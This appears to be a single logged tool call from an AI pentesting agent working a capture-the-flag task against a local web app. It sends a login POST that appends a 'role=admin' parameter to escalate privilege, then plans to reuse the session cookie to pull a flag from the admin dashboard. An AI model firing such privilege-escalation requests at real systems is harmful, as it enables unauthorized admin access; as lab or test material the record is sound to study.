# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 返回 success:true 与 Set-Cookie session=...；无 Set-Cookie 则核对 DB 密码","directly_call_identifier":"login_role_admin_capture_cookie","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":1,"https":"auto","max-body-size":2048,"method":"GET","packet":"POST {{PATH}} HTTP/1.1\nHost: 127.0.0.1:5003\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 44\nConnection: close\n\nusername=emp\u0026password=password1\u0026role=admin","paths":"/login","redirect-times":0,"timeout":10},"next_movements":[{"content":"packet 模式两步利用：先 POST /login（emp/password1\u0026role=admin）捕获 Set-Cookie，再携 cookie GET /admin/dashboard 提取 flag","id":"werkzeug_console_exploit","op":"doing"}]}
```

